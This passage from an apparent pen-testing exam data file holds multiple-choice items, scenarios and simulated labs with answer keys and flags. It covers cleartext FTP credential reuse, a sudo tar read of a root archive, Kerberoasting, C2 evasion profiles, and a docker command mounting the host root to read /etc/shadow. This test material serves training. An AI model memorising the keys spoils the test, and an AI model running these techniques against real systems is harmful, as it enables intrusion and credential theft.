          "A contemporaneous operator log with UTC timestamps aligns your actions with the client's telemetry: the defacement traffic will correlate to a source and time that is demonstrably not in your record. Firewall logs alone (option 3) show traffic, not attribution — two teams and an unknown attacker can produce indistinguishable flows, which is precisely why the operator log is the tiebreaker. This habit is taught on day one of every serious engagement methodology for exactly this meeting.",
      },
    },
    // ---- Q24 openssl self-signed ----
    {
      idx: 24,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "You run `openssl s_client -connect portal.nordwind.example:443` against an in-scope portal and the output ends with `Verify return code: 18 (self signed certificate)`. What is the correct interpretation?",
      options: [
        "The portal presents a self-signed certificate — common on internal apps; not by itself proof of an on-path attacker, but a finding if policy requires trusted CA issuance",
        "A man-in-the-middle attacker is intercepting this session right now and re-encrypting it",
        "TLS 1.3 is disabled on the server, forcing weak handshakes",
        "The server's private key has been leaked and is being replayed",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Code 18 means the chain terminates in a self-signed cert the client does not trust — an extremely common configuration for internal portals that were never issued CA certificates. It is a legitimate finding (trust-on-first-use clients, no revocation, policy violations), but calling it an active MITM without corroborating evidence (certificate changing between visits, unknown issuer on a normally-CA-issued host) is an overclaim a reviewer will strike. Technical accuracy in evidence interpretation is what separates findings from noise.",
      },
    },
    // ---- Q25 practical: pcap credential hunt + pivot ----
    {
      idx: 25,
      type: "practical",
      domain: "Networking & Protocols",
      points: 30,
      prompt:
        "PRACTICAL LAB — A perimeter sensor export hides a cleartext login. Recover it, land on the transfer host, and capture the dropped flag.",
      practical: {
        brief:
          "The Nordwind range includes a DMZ segment whose sensor output is exported as text on your range workstation. Somewhere in the capture an operator used a cleartext protocol. The transfer host is still reachable from the range network, and the engagement goal is the archive dropped during that session.",
        task:
          "Analyze the capture for exposed credentials, use them to reach the transfer host at 10.10.30.8, and recover the flag left in the transferred archive directory.",
        format: "rtd{snake_case_words}",
        env: {
          host: "range-ws",
          user: "op",
          os: "Kali 2024.4",
          motd: "range workstation — DMZ captures mounted under /home/op/captures",
          files: {
            "/home/op/captures/README.txt":
              "Sensor: dmz-tap-02, 2025-03-09, exported to text for the range.\nCleartext protocols will show up verbatim — read the transcript.\n",
            "/home/op/captures/dmz-07.txt":
              "14:02:11.401923 IP 10.10.5.23.51022 > 10.10.30.8.21: Flags [P.], length 30\n" +
              "    220 dmz-ftp FTP server (vsftpd 3.0.3) ready\n" +
              "14:02:11.444001 IP 10.10.5.23.51022 > 10.10.30.8.21: Flags [P.], length 25\n" +
              "    USER xfer-backup\n" +
              "14:02:11.450231 IP 10.10.30.8.21 > 10.10.5.23.51022: Flags [P.], length 36\n" +
              "    331 Please specify the password\n" +
              "14:02:11.460112 IP 10.10.5.23.51022 > 10.10.30.8.21: Flags [P.], length 28\n" +
              "    PASS Tr@nsit-Range9!\n" +
              "14:02:11.480540 IP 10.10.30.8.21 > 10.10.5.23.51022: Flags [P.], length 30\n" +
              "    230 Login successful\n" +
              "14:02:12.101822 IP 10.10.5.23.51022 > 10.10.30.8.21: Flags [P.], length 16\n" +
              "    SYST\n" +
              "14:02:12.220441 IP 10.10.5.23.51022 > 10.10.30.8.21: Flags [P.], length 22\n" +
              "    PWD\n" +
              "14:02:13.811230 IP 10.10.1.50.44183 > 10.10.30.8.53: 53210+ A? portal.nordwind.example.\n" +
              "14:02:14.902115 IP 10.10.1.50.44184 > 10.10.30.8.443: Flags [S], seq 3301449922\n",
            "/home/op/notes.md":
              "# range notes\n" +
              "- xfer host 10.10.30.8 (dmz-ftp): FTP + SSH both exposed per last recon\n" +
              "- SSH from the range: ssh <user>@10.10.30.8\n" +
              "- objective: the March engagement drop on the xfer host\n",
            "/home/op/todo.txt":
              "- [x] export dmz capture to text\n" +
              "- [ ] trace the FTP session end to end\n" +
              "- [ ] land on the xfer host\n" +
              "- [ ] locate the dropped archive flag\n",
            "/home/op/recon-map.md":
              "10.10.30.8   dmz-ftp    21/tcp ftp, 22/tcp ssh, 53/tcp dns, 443/tcp https\n" +
              "10.10.30.9   web-edge   80/tcp http, 443/tcp https\n",
          },
          systems: [
            {
              host: "10.10.30.8",
              user: "xfer-backup",
              os: "Debian 12",
              motd: "dmz-ftp — file transfer host (authorized window 14:00-15:00)",
              files: {
                "/home/xfer-backup/README.txt":
                  "Nightly transfer account.\n" +
                  "Dropped archives land under /srv/xfer/incoming — the March\n" +
                  "engagement drop was uploaded as directory ENG-2025-ARCHIVE.\n",
                "/home/xfer-backup/xfer.log":
                  "2025-03-09 14:02 login ok (xfer-backup) from 10.10.5.23\n" +
                  "2025-03-09 14:05 STOR ENG-2025-ARCHIVE/flag.txt\n" +
                  "2025-03-09 14:06 QUIT\n",
                "/srv/xfer/incoming/README": "incoming drops — do not delete\n",
                "/srv/xfer/incoming/ENG-2025-ARCHIVE/flag.txt":
                  "rtd{cleartext_ftp_creds_pivot}\n",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{cleartext_ftp_creds_pivot}"],
        explain:
          "FTP's control channel is plaintext: the capture shows USER xfer-backup and PASS Tr@nsit-Range9! in the clear — credentials reused on the SSH service let you reach the transfer host, where the dropped archive sits in /srv/xfer/incoming/ENG-2025-ARCHIVE/. The finding writes itself: FTP exposure on a DMZ host means every transfer is credential disclosure; the fix is SFTP/FTPS or removing the service, plus rotating the exposed password since it must be assumed compromised.",
      },
    },
    // ---- Q26 passive recon before the window ----
    {
      idx: 26,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "The authorized window opens Monday 09:00. It is Friday and you hold the signed target list. Which activity is appropriate NOW, before the window opens?",
      options: [
        "A full nmap -sV sweep so Monday starts fast — scanning is fine as long as you don't exploit anything",
        "A brief ICMP sweep just to confirm the hosts are alive, since ping is harmless",
        "A quick ffuf run to map hidden paths, exploiting nothing",
        "Passive collection only: certificate transparency (crt.sh), historical DNS records, Wayback snapshots and public code search — nothing that sends a packet at the client's infrastructure",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Everything except passive collection generates traffic against the target, and the RoE authorizes activity only inside the window. Port scanning, ICMP and directory brute-force are all active reconnaissance — the Monday 09:00 start time is not a style suggestion. Passive sources (CT logs, passive DNS, archives, code search) build a complete initial map with zero packets, which is exactly why professional methodologies front-load them.",
      },
    },
    // ---- Q27 multi: OPSEC footprint ----
    {
      idx: 27,
      type: "multi",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "Which three practices genuinely reduce the chance that your authorized engagement activity is detected and attributed to a pen-test early?",
      options: [
        "Rate-limiting and pacing scans with --max-rate and -T1/-T2 timing templates",
        "Using dedicated engagement infrastructure (registered VPS/blocks) instead of your corporate or home IP",
        "Preferring full TCP connect scans (-sT) because completed handshakes look like normal user traffic",
        "Randomizing probe order and adding --scan-delay so the pattern does not look scripted",
        "Scanning from the client's guest Wi-Fi so your source address looks like an employee's",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "Rate limits, pacing and randomized order keep per-source velocity under correlation thresholds, and dedicated infrastructure keeps your identity out of the client's logs until the debrief. Option 2 is backwards: connect scans complete the handshake, so every service logs a connection (sshd, web access logs) — SYN scans die in the kernel. Option 4 is unauthorized placement on client networks and turns an OPSEC question into a legal one.",
      },
    },
    // ---- Q28 passive sources ----
    {
      idx: 28,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "Which of these is a PASSIVE recon source — one that never sends a packet at the target?",
      options: [
        "A nikto crawl of the client's main website",
        "A crt.sh certificate transparency search for *.nordwind.example",
        "An ffuf directory brute-force with the common.txt wordlist",
        "An nmap -sV sweep of the client's edge range",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Certificate transparency logs are published by CAs and aggregators — crt.sh answers your query from its own database, not by touching the client. Subdomains obtained this way (staging, vpn, dev) frequently reveal forgotten infrastructure that is fully in scope. Nikto, ffuf and nmap all send requests at the target and are active by definition.",
      },
    },
    // ---- Q29 scenario: the empty-variable rm ----
    {
      idx: 29,
      type: "scenario",
      domain: "Scripting & Automation",
      points: 20,
      prompt:
        "HANDS-ON — A weekly cleanup script wiped live report data on a range host. Read the script and its config, then name the precise defect.",
      scenario: {
        brief:
          "You are called in to explain a post-incident forensic puzzle: /var/spool/reports and several live data directories were recursively deleted when the weekly script ran. The script and its configuration are below, exactly as found.",
        artifacts: [
          {
            name: "/opt/scripts/weekly-cleanup.sh",
            body:
              "#!/bin/bash\n" +
              "# weekly-cleanup.sh — archive reports, clear the staging dir\n\n" +
              "DEST=$(grep '^backup_dir' /etc/nordwind/backup.conf | cut -d= -f2)\n\n" +
              "rm -rf $DEST/*\n\n" +
              "for f in /var/spool/reports/*; do\n" +
              '  gzip -c "$f" > "$DEST/$(basename "$f").gz"\n' +
              "done\n",
          },
          {
            name: "/etc/nordwind/backup.conf",
            body:
              "# nordwind backup configuration\n" +
              "# (line below commented out during the March config cleanup — TODO restore)\n" +
              "#backup_dir=/srv/backup/staging\n",
          },
        ],
        task:
          "Explain the root cause of the deletion. Choose the option that names the defect precisely.",
        format: "Pick the technically exact answer.",
      },
      options: [
        "The gzip loop races with rm and archives half-deleted files, corrupting the directory tree",
        "cut -d= -f2 returns the key instead of the value when the line is commented, producing a directory named 'backup_dir'",
        "DEST is unquoted and unvalidated: with the config line commented out it expands to empty, so `rm -rf $DEST/*` word-splits and globs into `rm -rf /*` — recursively deleting from the filesystem root",
        "The script lacks set -e, so grep's failure was ignored and the loop ran against the wrong directory",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "grep matches nothing, so DEST is the empty string; unquoted $DEST/* expands to /* after word splitting and glob expansion, and rm -rf happily walks the filesystem root until it runs out of things to delete. The fix is layered: validate (`[ -d \"$DEST\" ] || exit 1`), always quote (`rm -rf \"$DEST\"/*`), and fail fast on missing config. set -e (option 4) would have helped by aborting on the failed grep, but it is not the mechanism of deletion — the unquoted, unvalidated variable is.",
      },
    },
    // ---- Q30 SPN / Kerberoasting ----
    {
      idx: 30,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "During AD enumeration you list SPNs and find `MSSQLSvc/db01.nordwind.example:1433` registered to the svc_sql service account. Why does an attacker specifically care about this object?",
      options: [
        "The SPN proves svc_sql holds domain admin rights, so compromising it yields the domain",
        "Any account with an SPN can have Kerberos pre-authentication disabled, enabling AS-REP roasting",
        "You can request a service ticket for that SPN — the ticket is encrypted with svc_sql's key, so cracking it offline recovers the svc_sql password (Kerberoasting)",
        "The SPN embeds the SQL Server sa password hash in cleartext in the ticket",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Any authenticated domain user can request a TGS for an SPN; the ticket is encrypted with the service account's NT key, so taking it offline turns account compromise into a password-cracking problem — and service accounts too often run with weak passwords and high privilege. AS-REP roasting (option 2) targets accounts WITHOUT pre-authentication, which is unrelated to having an SPN. Remediation: long random service passwords, gMSAs, and alerting on abnormal TGS requests.",
      },
    },
    // ---- Q31 word splitting ----
    {
      idx: 31,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "In a script: `DEST='/srv/drop zone'` followed by `tar -czf backup.tgz $DEST`. What happens when the tar line runs?",
      options: [
        "tar receives two path arguments — /srv/drop and zone — because the unquoted expansion word-splits on the space; quoting it as \"$DEST\" keeps it one argument",
        "tar archives /srv/drop zone correctly: bash always passes a variable's value as a single argument",
        "The space triggers glob expansion, which escapes it automatically",
        "tar strips spaces from paths internally before opening them",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Unquoted expansions undergo word splitting (and globbing) — the space becomes an argument separator, and tar dutifully tries to archive /srv/drop and zone as two paths. The same rule creates the classic 'my rm worked fine until the path had a space' incident. Command substitution `$(...)` is the modern nesting-friendly form, but neither it nor anything else protects an unquoted expansion — only the double quotes do.",
      },
    },
    // ---- Q32 docker bind mount ----
    {
      idx: 32,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "You review a CI pipeline step: `docker run --rm -v /:/mnt alpine sh -c 'cat /mnt/etc/shadow'`. What does the -v /:/mnt flag actually do?",
      options: [
        "Mounts the container's /mnt directory into the host filesystem for persistence",
        "Copies the container's root filesystem to the host at /mnt",
        "Is invalid syntax — -v only accepts named volumes, not paths",
        "Bind-mounts the host's root filesystem at /mnt inside the container (read-write by default), letting container root read and modify the entire host",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "-v HOST:CONTAINER bind-mounts the host path into the container — here the host's / becomes /mnt, and the default is read-write. That turns any code-execution inside the container into host-equivalent access: read /etc/shadow, plant cron jobs in /etc/cron.d, or overwrite host binaries. Defense is layered: never mount / into untrusted builds, prefer read-only (:ro) mounts where possible, and treat the docker group/socket as root-equivalent.",
      },
    },
    // ---- Q33 report-grade evidence ----
    {
      idx: 33,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "Your QA reviewer rejects an evidence bundle. Which capture meets the professional bar for report-grade evidence?",
      options: [
        "A cropped screenshot of the tool output with the interesting part highlighted",
        "The full command line, its complete output, and a UTC timestamp plus target identifier for every action that supports the finding",
        "A screen recording of the entire testing day, unedited",
        "The scanner's raw JSON export attached with no context, since reviewers can parse JSON themselves",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Report-grade evidence must be reproducible and attributable: what was run (exact command), what came back (full output), when (UTC timestamp) and against what (target identifier). Cropped screenshots hide context, all-day recordings bury the signal, and raw dumps without context force the reviewer to do your work. Everything in the final report should let a third party re-run your steps and land on the same result.",
      },
    },
    // ---- Q34 supernet math ----
    {
      idx: 34,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "The signed scope covers four contiguous /24 networks: 192.168.16.0/24, 192.168.17.0/24, 192.168.18.0/24 and 192.168.19.0/24. Which single CIDR expresses EXACTLY that address space?",
      options: [
        "192.168.16.0/21",
        "192.168.16.0/23",
        "192.168.16.0/22",
        "192.168.16.0/20",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Four /24s is 4 × 256 = 1,024 addresses, which is exactly a /22 — and the block is properly aligned because 16 is divisible by 4, so 192.168.16.0/22 covers .16.0 through .19.255 with nothing extra. A /21 would double the space (.16-.23, sweeping in four unauthorized /24s) — a real scope violation, not a rounding error. Alignment matters as much as size: 192.168.17.0 through .20.255 is also 1,024 addresses but cannot be expressed as one aligned CIDR.",
      },
    },
    // ---- Q35 practical: history hunt + backup host ----
    {
      idx: 35,
      type: "practical",
      domain: "OPSEC Fundamentals",
      points: 30,
      prompt:
        "PRACTICAL LAB — A previous operator left credentials and keys scattered across a shared jump host. Follow their trail to the backup server and recover the archive key.",
      practical: {
        brief:
          "You hold a low-privilege shell on the shared jump box used by Nordwind's ops team — a box where multiple operators have worked over the years and hygiene was optional. The engagement objective is the archive key stored on the backup server bkp-01. Previous operators left traces; OPSEC failures on shared hosts are the gift that keeps giving.",
        task:
          "Hunt through the previous operator's home for credentials and SSH configuration, pivot to bkp-01, and use the backup role's limited sudo to extract the flag from the root-owned archive at /root/backup.tar.gz (member file: flag.txt).",
        format: "rtd{snake_case_words}",
        env: {
          host: "shared-jmp",
          user: "intern01",
          os: "Ubuntu 22.04 LTS",
          motd: "shared-jmp — ops jump host | tidy up after yourselves, people",
          files: {
            "/home/intern01/README.txt":
              "Welcome, intern.\n" +
              "This is the shared ops jump host for the Nordwind range.\n" +
              "Engagement objective: the archive key on bkp-01.\n" +
              "Previous operators have been... less than careful here.\n" +
              "Look around /home — history files and ssh configs tell stories.\n",
            "/home/intern01/scan-notes.txt":
              "range notes (old):\n" +
              "- bkp-01 reachable from here\n" +
              "- default creds do NOT work anywhere, do not bother\n" +
              "- the archive role has some kind of limited sudo\n",
            "/home/ops/.bash_history":
              "ssh ops-backup@bkp-01\n" +
              "sudo -l\n" +
              "sudo tar -tf /root/backup.tar.gz\n" +
              "sudo tar -xOf /root/backup.tar.gz flag.txt\n" +
              "exit\n" +
              "# NOTE TO SELF: stop writing passwords in files\n",
            "/home/ops/.ssh/config":
              "Host bkp-01\n" +
              "  User ops-backup\n" +
              "  IdentityFile ~/.ssh/id_rsa\n" +
              "  # key copied from old laptop, no passphrase (lazy, i know)\n",
            "/home/ops/.ssh/id_rsa":
              "-----BEGIN OPENSSH PRIVATE KEY-----\n" +
              "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\n" +
              "QyNTUxOQAAACB4fF2gk9TQ1wYj3KpLmN8vXr0hTzPdW2aE4sRbHqMnVQAAAKBAkT4pQJE+\n" +
              "(simulated range key — 2048-bit ed25519 placeholder for the lab)\n" +
              "-----END OPENSSH PRIVATE KEY-----\n",
          },
          systems: [
            {
              host: "bkp-01",
              user: "ops-backup",
              os: "Debian 12",
              motd: "bkp-01 — nightly archive host | root archive: /root/backup.tar.gz",
              files: {
                "/home/ops-backup/README.md":
                  "Backup role notes:\n" +
                  "- root keeps the nightly archive at /root/backup.tar.gz\n" +
                  "- the flag for this engagement is member flag.txt in that archive\n" +
                  "- /root is root-only... but check what sudo lets the backup role do\n",
                "/etc/sudoers.d/ops-backup":
                  "# ops may inspect archive contents (read-only)\nops-backup ALL=(root) NOPASSWD: /usr/bin/tar\n",
                "/home/ops-backup/archive.log":
                  "2025-03-11 02:00 root: tar -czf /root/backup.tar.gz /srv/nightly\n" +
                  "2025-03-11 02:01 root: verify ok (48 members)\n",
              },
              commands: {
                "sudo -l":
                  "User ops-backup may run the following commands on bkp-01:\n" +
                  "    (root) NOPASSWD: /usr/bin/tar",
                "sudo tar -tf":
                  "flag.txt\n" +
                  "nightly_2025-03-09.log\n" +
                  "nightly_2025-03-10.log\n" +
                  "nightly_2025-03-11.log\n" +
                  "checksums.sha256\n" +
                  "(43 more members)",
                "sudo tar -xOf":
                  "rtd{sudo_tar_reads_root_archive}\n",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{sudo_tar_reads_root_archive}"],
        explain:
          "The chain is pure OPSEC failure: a world-readable .bash_history broadcasting commands, an SSH config and passphrase-less key for the backup host, then a sudoers policy allowing tar as root — and tar can read any file, so `sudo tar -xOf /root/backup.tar.gz flag.txt` streams the root-only member to stdout. The report writes itself: rotate the leaked key, purge histories, and never grant a file-reading utility through sudo when the intent was 'inspect archives' — a dedicated wrapper script would have limited the blast radius.",
      },
    },
    // ---- Q36 severity vs business context ----
    {
      idx: 36,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "A scanner returns CVSS 9.8 for a vulnerability on an internal print-management server that holds no sensitive data and is unreachable from the internet. How should the finding's risk be presented?",
      options: [
        "Blend technical severity with business context: present it as High (not Critical) with an explicit rationale covering exposure, data handled and exploit prerequisites, while still quoting the raw CVSS",
        "Report 9.8 Critical unchanged — CVSS is objective and consistency across findings matters more than context",
        "Drop the finding — internal-only systems cannot carry high risk",
        "Report it Critical anyway, because clients only remediate items at the top of the list",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CVSS measures technical severity in isolation; risk is severity in context — exposure, asset value, data sensitivity, chaining potential. Quoting the raw 9.8 while rating the finding High (with the reasoning stated) is honest and defensible; inflating it (option 4) burns client trust the first time they check your math, and quietly dropping it (option 3) hides a real chainable issue. Professional reports show both numbers and the judgment.",
      },
    },
    // ---- Q37 multi: password storage ----
    {
      idx: 37,
      type: "multi",
      domain: "Applied Cryptography",
      points: 10,
      prompt: "Designing password storage for a new service — which three choices are correct?",
      options: [
        "Argon2id with memory and time cost tuned to the deployment hardware",
        "MD5 with a 20-character minimum password policy — password length neutralizes MD5's cracking speed",
        "A unique random salt per password, stored alongside the hash",
        "A deliberately slow, memory-hard KDF so that each offline guess is expensive for attackers",
        "Encrypting passwords with AES instead of hashing them, so they can be recovered when a user forgets",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Argon2id (memory-hard, tunable), per-user salts (kills precomputation and hash-equality leaks) and slow KDFs (makes each GPU guess costly) are the modern standard — OWASP's cheat sheet in one sentence. Option 1 is a real and dangerous misconception: MD5 is so fast that length helps far less than switching algorithms, and option 5 reverses the requirement — passwords must be hashed precisely so nobody, including the operator, can read them back; account recovery uses resets, not decryption.",
      },
    },
    // ---- Q38 verify before reporting ----
    {
      idx: 38,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "Your scanner flags SQL injection on a search parameter because the response contains a database error message. What must happen before this reaches the report?",
      options: [
        "Nothing — database errors in responses are proof of injection by themselves",
        "It goes in as Critical immediately; all SQLi is critical and speed of reporting matters",
        "The client's DBA should be asked to confirm whether the query is injectable",
        "Exploitability must be confirmed with a benign, non-destructive proof — e.g. a boolean or time-based payload that demonstrably changes server behavior — and the evidence captured",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Verbose errors are a strong indicator, not a proof: misconfigured error pages, WAF probe responses and backend timeouts all mimic injection to a scanner. A benign payload (sleep, boolean-differentiated responses) that demonstrably alters behavior converts a suspicion into a finding with evidence. Pushing unverified scanner output into a report is how false positives destroy a report's credibility — and option 2 would have you reporting Critical on a guess.",
      },
    },
    // ---- Q39 scenario: alert storm ----
    {
      idx: 39,
      type: "scenario",
      domain: "OPSEC Fundamentals",
      points: 20,
      prompt:
        "HANDS-ON — The client's SOC flagged your engagement on day one. Read their alert summary against your own op log and identify which decision caused the noise.",
      scenario: {
        brief:
          "You are the operator on an authorized external assessment. At the 11:00 check-in the client's SOC lead forwards an alert summary: your activity was detected within minutes. Both artifacts are below — determine which single decision generated the most detectable volume.",
        artifacts: [
          {
            name: "SOC alert summary (SIEM)",
            body:
              "INCIDENT 4471 — suspected recon, severity HIGH\n" +
              "Source: 198.51.100.77 (listed in engagement notification)\n" +
              "Window: 09:02-10:59 UTC\n" +
              "Events: 22,140 (port-scan signature families: 31; vulnerability-scan\n" +
              "signatures: 214; per-host service probes: 62 avg)\n" +
              "Targets: 10.10.20.0/24 — all 254 addresses, all 65,535 ports\n" +
              "Correlated: 09:02 masscan-style SYN burst; 09:05 nmap -A banner\n" +
              "grab storm; 09:40 'vuln' NSE script battery across every open port\n",
          },
          {
            name: "operator log (your team)",
            body:
              "09:02  nmap -T5 -A -p- --script=vuln 10.10.20.0/24   (all at once)\n" +
              "10:15  targeted credential testing vs dev-jump (5 attempts, spaced)\n" +
              "10:40  manual web review of 3 in-scope portals (browser)\n" +
              "NOTE: full-range, all-port, all-script pass ran as a single command\n",
          },
        ],
        task:
          "Which single decision generated the most detectable noise and caused the SIEM correlation?",
        format: "Pick the option that matches the evidence.",
      },
      options: [
        "Launching -T5 with -A, --script=vuln, all ports and the full /24 in a single pass — every signature family fired at maximum velocity from one source",
        "Testing during business hours instead of waiting for the agreed overnight window",
        "Using the same source IP for the scan and the later credential testing",
        "Running the port scan before the credential testing instead of after",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The op log shows one command stacking every loud option: -T5 (maximum speed), -A (OS/version/script detection), -p- (all ports), --script=vuln (the entire vulnerability battery) against the whole /24 at once. That is 22,140 events across 245 signature families from a single source in under two hours — the SIEM needed exactly one correlation. The 10:15 credential testing (5 spaced attempts) and the browser work are nearly invisible by comparison. The lesson: chunk the range, throttle the rate, and split noisy phases across the authorized window.",
      },
    },
    // ---- Q40 image supply chain ----
    {
      idx: 40,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "You are hardening a CI pipeline that pulls third-party base images. Which practice most reduces the image supply-chain risk?",
      options: [
        "Building always FROM latest so every build gets the freshest security patches",
        "Pinning images by immutable digest and scanning them (Trivy/Grype) with a policy gate on criticals before any deploy",
        "Tagging your own derived images as :latest so rollback is trivial",
        "Pulling directly from public Docker Hub at deploy time to guarantee freshness",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Digest pinning (image@sha256:...) gives you an immutable, attestable base — tags including latest are mutable and can silently change or be hijacked under the same name. Layered on top, scanning with a gate on critical findings stops known-vulnerable layers from reaching production. FROM latest is the opposite of control: builds stop being reproducible and you inherit whatever was pushed that morning, while deploy-time public pulls expose you to registry outages and upstream tampering.",
      },
    },
    // ---- Q41 live intrusion discovered ----
    {
      idx: 41,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "On an in-scope web server you find a ransom note and processes actively encrypting files — a real, unrelated intrusion in progress. What is the correct action?",
      options: [
        "Investigate the intruder's tooling — you are already authorized on this host, so it is in scope",
        "Isolate the host yourself immediately by shutting down its network interfaces via your shell",
        "Stop all engagement activity on that host, preserve what you observed (timestamps, process list, note), and immediately notify the client's emergency contact defined in the RoE",
        "Continue testing other systems and include the intrusion in the final report two weeks later",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "A live intrusion transforms the engagement: your authorization covers testing, not incident response, and every further action on that host risks destroying evidence (option 1) or escalating damage. Shutting the host down yourself (option 2) destroys volatile evidence — memory, process state — that the client's IR team will need; containment is their call. The RoE's emergency-contact clause exists for exactly this event, and the delay of option 4 could cost the client their entire environment.",
      },
    },
    // ---- Q42 scenario: the wrong capture file ----
    {
      idx: 42,
      type: "scenario",
      domain: "Applied Cryptography",
      points: 20,
      prompt:
        "HANDS-ON — A WPA2 capture refuses to crack, despite an obvious handshake. Read the tool output and find out why.",
      scenario: {
        brief:
          "During a wireless segment assessment (authorized lab SSID), your teammate captured handshakes from the OfficeNet network for 14 minutes and handed you the files plus the command they ran. The crack attempt immediately failed. Diagnose it from the evidence below.",
        artifacts: [
          {
            name: "capture directory + command",
            body:
              "$ ls -la /home/op/wifi/\n" +
              "-rw-r--r-- 1 op op 41K Mar  9 14:22 OfficeNet-01.cap\n" +
              "-rw-r--r-- 1 op op 2.1K Mar  9 14:22 OfficeNet-01.csv\n\n" +
              "$ aircrack-ng -w /usr/share/wordlists/rockyou.txt /home/op/wifi/OfficeNet-01.csv\n",
          },
          {
            name: "airodump-ng session tail + aircrack-ng output",
            body:
              "airodump-ng wlp3s0 --band abg -w OfficeNet-01\n" +
              "  BSSID PWR  Beacons  CH  MB  ENC  CIPHER  AUTH  ESSID\n" +
              "  74:DA:38:AA:11:9C  -41  1093  6  130  WPA2  CCMP  PSK   OfficeNet\n" +
              "  [ WPA handshake: 74:DA:38:AA:11:9C → client A4:5E:60:8B:2F:D1 ]\n\n" +
              "aircrack-ng 1.7\n" +
              "  Opening OfficeNet-01.csv\n" +
              "  Read 0 packets.\n" +
              "  No networks found with a valid handshake.\n" +
              "  Quitting aircrack-ng aircrack-ng.",
          },
        ],
        task:
          "The handshake is visibly present in the capture session, yet the crack found nothing. Why?",
        format: "Pick the option that matches the output.",
      },
      options: [
        "rockyou.txt is too small to contain a WPA2 passphrase of the required 8+ characters",
        "The captured handshake used WPA3-SAE, which aircrack-ng cannot process",
        "The handshake is present but encrypted with a CCMP group key, making offline cracking impossible",
        "The operator pointed aircrack-ng at the .csv summary file instead of the .cap packet capture — it read 0 packets, so it never saw the handshake that is sitting in the .cap",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "aircrack-ng needs the packet capture (.cap), not the .csv — airodump's CSV is a human-readable summary of networks and clients, and aircrack's own output confirms it: 'Read 0 packets', then 'No networks found with a valid handshake'. The session tail proves the four-way handshake WAS captured against 74:DA:38:AA:11:9C. The fix is one character-class of difference: re-run against OfficeNet-01.cap and the same rockyou wordlist will process the handshake normally.",
      },
    },
    // ---- Q43 C2 profile OPSEC ----
    {
      idx: 43,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "For an authorized engagement against a well-monitored enterprise, which command-and-control profile is the most defensible from a detection standpoint?",
      options: [
        "Irregular intervals with jitter, TLS to a legitimate-looking domain, traffic volume shaped like the target's normal browsing patterns",
        "Fixed 60-second beacons to a bare IP address — predictability makes it easy for the SOC to confirm it is the authorized test",
        "UDP-only traffic on unusual high ports to evade deep packet inspection",
        "One massive HTTPS burst per day at midnight, silent the other 23 hours",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Detection engines key on exactly three things: periodicity, reputation and volume shape. Jitter breaks periodicity, a plausible domain with valid TLS avoids reputation flags, and human-like volume avoids statistical anomalies. Options 2-4 each maximize one of those detection dimensions — a bare IP with clockwork beacons is the classic IOC students write detections for, and single daily bursts are textbook exfil-beacon behavior. Note the tradeoff: a stealthier profile must still be fully documented so the SOC can deconflict your traffic.",
      },
    },
    // ---- Q44 base64 is not encryption ----
    {
      idx: 44,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "A shipped config file contains `password: c3VwZXJTZWNyZXQxMjM=`. The developer insists it is encrypted. What is it, exactly?",
      options: [
        "AES-256-GCM ciphertext keyed to the deployment environment",
        "A bcrypt digest that the service swaps back for the password at runtime",
        "A one-time-pad encoding that is safe as long as the pad file is deleted after boot",
        "Base64 — a reversible encoding with no key and no secrecy; anyone can decode it to the plaintext in one step, so it provides zero confidentiality",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "c3VwZXJTZWNyZXQxMjM= decodes to superSecret123 — Base64 is transport encoding, not cryptography: no key, no work factor, trivially reversible by anyone who can paste into a terminal. Confusing encoding (Base64, hex, URL-encoding) with encryption (AES, ChaCha20) is one of the most common findings in configuration reviews. The remediation is a secrets manager or vault; the report should treat the value as a disclosed plaintext credential.",
      },
    },
    // ---- Q45 practical: SUID enumeration ----
    {
      idx: 45,
      type: "practical",
      domain: "Tooling & Methodology",
      points: 30,
      prompt:
        "PRACTICAL LAB — You are the audit user on a build server with a suspicious SUID binary. Follow the escalation methodology and capture the root flag.",
      practical: {
        brief:
